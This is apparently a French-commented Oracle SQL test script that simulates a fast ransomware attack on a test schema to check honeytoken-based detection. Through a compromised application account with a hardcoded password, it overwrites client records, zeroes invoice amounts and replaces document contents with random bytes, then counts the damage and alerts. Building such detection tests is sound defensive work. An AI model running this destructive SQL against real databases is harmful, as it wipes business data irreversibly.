-- ============================================================
-- T2_03_attaque_rapide.sql  (T2-A)
-- Ransomware simule RAPIDE : enumere TOUTES les tables du schema
-- (donc touche le honeytoken), modifie toutes les lignes sans pause.
-- Donnees de test uniquement. Changer pdb pour un autre environnement.
-- ============================================================
DEFINE pdb = freepdb1
SET LINESIZE 150

-- Le pirate utilise le compte applicatif compromis
CONNECT app_compta/"App#2026"@localhost:1521/&pdb
SHOW USER
SET SERVEROUTPUT ON

DECLARE
  v_n     NUMBER;
  v_total NUMBER := 0;
  v_debut TIMESTAMP := SYSTIMESTAMP;
BEGIN
  -- Enumeration de toutes les tables du schema cible (ordre alphabetique)
  FOR t IN (SELECT table_name FROM all_tables
             WHERE owner = 'SHIELD_OWNER'
               AND table_name <> 'HONEYTOKEN_ALERTS'
             ORDER BY table_name) LOOP

    IF t.table_name = 'ARCHIVE_FACTURES_BACKUP' THEN
      UPDATE shield_owner.archive_factures_backup SET montant = 0;
    ELSIF t.table_name = 'CLIENTS' THEN
      UPDATE shield_owner.clients
         SET nom = 'LOCKED_' || id_client,
             email = 'locked' || id_client || '@ransom.invalid';
    ELSIF t.table_name = 'FACTURES' THEN
      UPDATE shield_owner.factures SET montant = 0, statut = 'ANNULEE';
    ELSIF t.table_name = 'DOCUMENTS' THEN
      -- "chiffrement" : contenu remplace par des octets aleatoires (entropie max)
      UPDATE shield_owner.documents
         SET contenu = TO_BLOB(DBMS_CRYPTO.RANDOMBYTES(2000));
    ELSE
      CONTINUE;
    END IF;

    v_n := SQL%ROWCOUNT;
    v_total := v_total + v_n;
    COMMIT;
    DBMS_OUTPUT.PUT_LINE(RPAD(t.table_name, 28) || v_n || ' lignes modifiees');
  END LOOP;

  DBMS_OUTPUT.PUT_LINE('TOTAL lignes modifiees : ' || v_total);
  DBMS_OUTPUT.PUT_LINE('Duree (secondes)        : ' ||
    ROUND(EXTRACT(SECOND FROM (SYSTIMESTAMP - v_debut))
        + 60 * EXTRACT(MINUTE FROM (SYSTIMESTAMP - v_debut)), 2));
END;
/

-- Verification : etat des donnees apres l'attaque
SELECT COUNT(*) AS docs_encore_lisibles
FROM shield_owner.documents
WHERE DBMS_LOB.INSTR(contenu, UTL_RAW.CAST_TO_RAW('FACTURE'), 1, 1) = 1;
SELECT COUNT(*) AS nb_factures, SUM(montant) AS somme_montants,
       COUNT(CASE WHEN statut='PAYEE' THEN 1 END) AS nb_payees
FROM shield_owner.factures;
SELECT COUNT(*) AS alertes_honeytoken FROM shield_owner.honeytoken_alerts;